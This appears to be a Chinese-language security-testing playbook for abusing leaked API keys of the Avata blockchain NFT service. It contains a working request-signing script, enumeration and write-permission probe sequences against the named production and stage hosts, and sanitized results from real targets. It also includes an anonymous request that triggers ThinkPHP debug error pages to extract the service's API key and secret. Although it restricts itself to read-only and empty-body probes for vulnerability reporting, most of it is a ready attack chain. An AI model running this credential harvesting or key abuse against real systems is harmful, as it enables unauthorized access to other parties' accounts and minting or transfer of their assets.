签名与验活脚本（密钥走环境变量，勿硬编码）：

```python
import json, hashlib, time, urllib.request, urllib.parse, urllib.error, os
API_KEY = os.environ['AVATA_KEY']; API_SECRET = os.environ['AVATA_SECRET']
DOMAIN = 'https://apis.avata.bianjie.ai'   # stage 环境换成 https://stage.apis.avata.bianjie.ai

def sign(method, path, query=None, body=None):
    query = query or {}
    ts = str(int(time.time() * 1000))
    sp = {'path_url': path}
    for k, v in query.items(): sp['query_' + k] = v
    if body is not None:
        for k, v in body.items(): sp['body_' + k] = v
    signstr = json.dumps(sp, separators=(',', ':'), sort_keys=True, ensure_ascii=False)
    sig = hashlib.sha256((signstr + ts + API_SECRET).encode()).hexdigest()
    return signstr, ts, sig

def call(method, path, query=None, body=None):
    signstr, ts, sig = sign(method, path, query, body)
    url = DOMAIN + path + (('?' + urllib.parse.urlencode(query)) if query else '')
    data = json.dumps(body, ensure_ascii=False).encode() if body is not None else None
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header('Content-Type', 'application/json')
    req.add_header('X-Api-Key', API_KEY)
    req.add_header('X-Timestamp', ts)
    req.add_header('X-Signature', sig)
    try:
        r = urllib.request.urlopen(req, timeout=30)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

# 1) 身份
print(call('GET', '/v1beta1/accounts', {'account': '<ADMIN_ADDR>', 'limit': '10'}))
# 2) 只读清点
print(call('GET', '/v1beta1/accounts', {'limit': '50', 'offset': '0'}))
print(call('GET', '/v1beta1/nft/nfts', {'limit': '50', 'owner': '<ADMIN_ADDR>'}))
print(call('GET', '/v1beta1/mt/mts/<CLASS_ID>/<ADMIN_ADDR>/balances', {'limit': '50'}))
# 3) 写权限探针（body 必须为空 dict，禁止带真实参数）
print(call('POST', '/v1beta1/account', None, {}))
print(call('POST', '/v1beta1/mt/mt-transfers/<CLASS_ID>/<ADMIN_ADDR>/<MT_ID>', None, {}))
print(call('POST', '/v1beta1/nft/nfts/<NFT_CLASS_ID>', None, {}))
# 4) 对照：无权限接口
print(call('GET', '/v1beta1/orders', {'limit': '20'}))
```

只读测绘序列：

```
GET /v1beta1/accounts?limit=50
GET /v1beta1/accounts?limit=50&name=<name>
GET /v1beta1/mt/classes?limit=50&owner=<admin>
GET /v1beta1/mt/mts?class_id=<class>&limit=50
GET /v1beta1/mt/mts/<class>/<mt_id>
GET /v1beta1/mt/mts/<class>/<account>/balances?limit=50
GET /v1beta1/nft/classes?limit=50&owner=<admin>
GET /v1beta1/nft/nfts?limit=50&owner=<admin>
GET /v1beta1/orders?limit=20          # 常见 403，作对照
GET /v1beta1/tx/queue/info?operation_id=<op>   # 常见 501
```

写接口授权探针（body 必须是 {}，绝不能带有效参数）：

```
POST /v1beta1/account {}
POST /v1beta1/accounts {}
POST /v1beta1/mt/classes {}
POST /v1beta1/mt/mt-mints/<class>/<mt_id> {}
POST /v1beta1/mt/mt-transfers/<class>/<owner>/<mt_id> {}
POST /v1beta1/nft/nfts/<class_id> {}
POST /v1beta1/mt/class-transfers/<class>/<owner> {}
```

判读：

- 400 {"error":{...,"message":"<field> is a required field"}} → 已授权（仅缺参数）
- 403 {"error":{"code":"FORBIDDEN","message":"The project does not have permission to call this interface"}} → 无权限
- 200 有数据（只读）+ 写接口 400 → 可铸造/转让该商户链上资产，critical
- TLS EOF → 网关丢弃/风控，隔 3-5s 换路径重试或判为不确定

实测样例（task#203，已脱敏）：

- GET /v1beta1/accounts?account=<admin>&limit=10 → 200 {"total_count":1,"accounts":[{"account":"<admin>","name":"<业务短名>","status":1}]}
- GET /v1beta1/accounts → 200 total_count=14224
- GET /v1beta1/nft/nfts?owner=<admin> → 200 total_count=80961（status=active）
- GET /v1beta1/mt/mts/<class>/<mt_id> → 200 {"data":"<业务标签>","owner_count":4776,"mt_count":1000300,"mint_times":4}
- GET /v1beta1/mt/mts/<class>/<admin>/balances → 200 {"total_count":1,"mts":[{"amount":430040}]}
- POST /v1beta1/mt/mt-transfers/... {} → 400 {"code_space":"MT","code":"BAD_REQUEST","message":"recipient is a required field"}
- POST /v1beta1/account {} → 400 {"code_space":"ACCOUNT","code":"BAD_REQUEST","message":"operation_id is a required field"}
- POST /v1beta1/nft/nfts/<class_id> {} → 400 {"message":"name is a required field"}
- GET /v1beta1/orders → 403 FORBIDDEN（对照）

影响闭环写法（报告用）：身份（密钥绑定的管理链账户 name 与业务域名吻合）→ 只读规模（链账户数 / NFT 类别与持有数 / MT 总量与持有人 / 管理地址余额）→ 写授权（写接口空 body 返回 400 而非 403）→ 结论：持有该密钥即可将链上资产铸造/转让至任意地址、任意增发稀释资产。只读 200 且写接口全 403 时只按信息泄露定级，不要拔高。

纪律：只发 GET 与 body={} 探针；写操作需业务授权，执行前应报备并保留精确清单。

---

## 环境变体：stage 测试网关（同签名，只换 DOMAIN）

- 端点 `https://stage.apis.avata.bianjie.ai` 与生产 `https://apis.avata.bianjie.ai` 的签名算法、v1beta1 路由、错误语义完全一致；把上面脚本的 `DOMAIN` 改掉即可复用，判读口径一字不改。
- 另一条独立取凭据路径（app_debug 页）：目标族 `devapi.<域名>` 开 `app_debug=1` 时，匿名请求即可触发未捕获异常：

```
POST /api/user/changemobile HTTP/1.1
Host: devapi.<域名>
Content-Type: application/x-www-form-urlencoded

mobile=19900000000&captcha=1
```

→ HTTP 500、约 71KB ThinkPHP System Error 页；在 “Server/Request Data” 段可取出 `PHP_AVATA_DOMAIN` / `PHP_AVATA_API_KEY` / `PHP_AVATA_API_SECRET`。同一目标族还有另一条触发路径 `GET /api/v1/index?page[]=1`（见同库 `thinkphp5-app-debug-env-vars-leak-array-param`，id 628）。
- **先确认 `PHP_AVATA_DOMAIN` 指向哪套网关再定级**：stage 项目只在测试链上有资产 → 按 high；生产项目且资产量大 → critical。不要默认按生产报。

stage 实测样例（task#252 / finding#305，已脱敏；全程只读 GET + body={} 探针，无链上写入）：

- `GET /v1beta1/accounts?limit=10` → 200 `total_count=512`，accounts name = `st` / `buyer1` / `seller1`（与业务品牌吻合，确认为目标自有 stage 项目）
- `GET /v1beta1/nft/classes?limit=10` → 200 `total_count=3390`
- `GET /v1beta1/mt/classes?limit=10` → 200 `total_count=880`
- `GET /v1beta1/mt/mts?limit=5` → 200 `total_count=989`
- `POST /v1beta1/account {}` → 400 `operation_id is a required field`
- `POST /v1beta1/nft/classes {}` → 400 `owner is a required field`
- `POST /v1beta1/nft/nfts/<class_id> {}` → 400 `name is a required field`
- `POST /v1beta1/mt/classes {}` → 400 `operation_id is a required field`
- `POST /v1beta1/mt/mt-mints/<class>/<mt_id> {}` → 400 `operation_id is a required field`
- `POST /v1beta1/mt/mt-transfers/<class>/<owner>/<mt_id> {}` → 400 `recipient is a required field`
- 对照 `GET /v1beta1/orders?limit=5` → 403 `FORBIDDEN: The project does not have permission to call this interface`
- 注：`GET /v1beta1/nft/nfts?limit=5` 在该 stage 项目返回 500 INTERNAL_ERROR（接口侧错误，非权限问题），资产清点改用 `nft/classes` 的 total_count。